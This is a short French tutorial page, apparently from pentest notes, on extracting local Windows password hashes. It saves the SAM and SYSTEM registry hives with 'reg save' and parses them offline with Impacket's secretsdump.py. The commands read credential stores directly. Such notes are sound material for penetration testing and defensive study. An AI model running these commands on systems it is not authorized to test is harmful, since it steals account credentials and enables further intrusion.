---
icon: key
---

# Extraction SAM avec fichiers de registre

### Sauvegarder les ruches SAM et SYSTEM

Depuis Windows :

```bash
reg save hklm\sam sam.save
```

Puis :

```bash
reg save hklm\system system.save
```

Ces fichiers sont ensuite transférés vers une machine Linux pour analyse hors ligne.

### Analyse avec Impacket

Sur Linux :

```bash
secretsdump.py -sam sam.save -system system.save LOCAL
```

Cette commande permet d’extraire les hashes locaux à partir des ruches de registre sauvegardées.

<figure><img src="../../.gitbook/assets/image (3299).png" alt=""><figcaption></figcaption></figure>
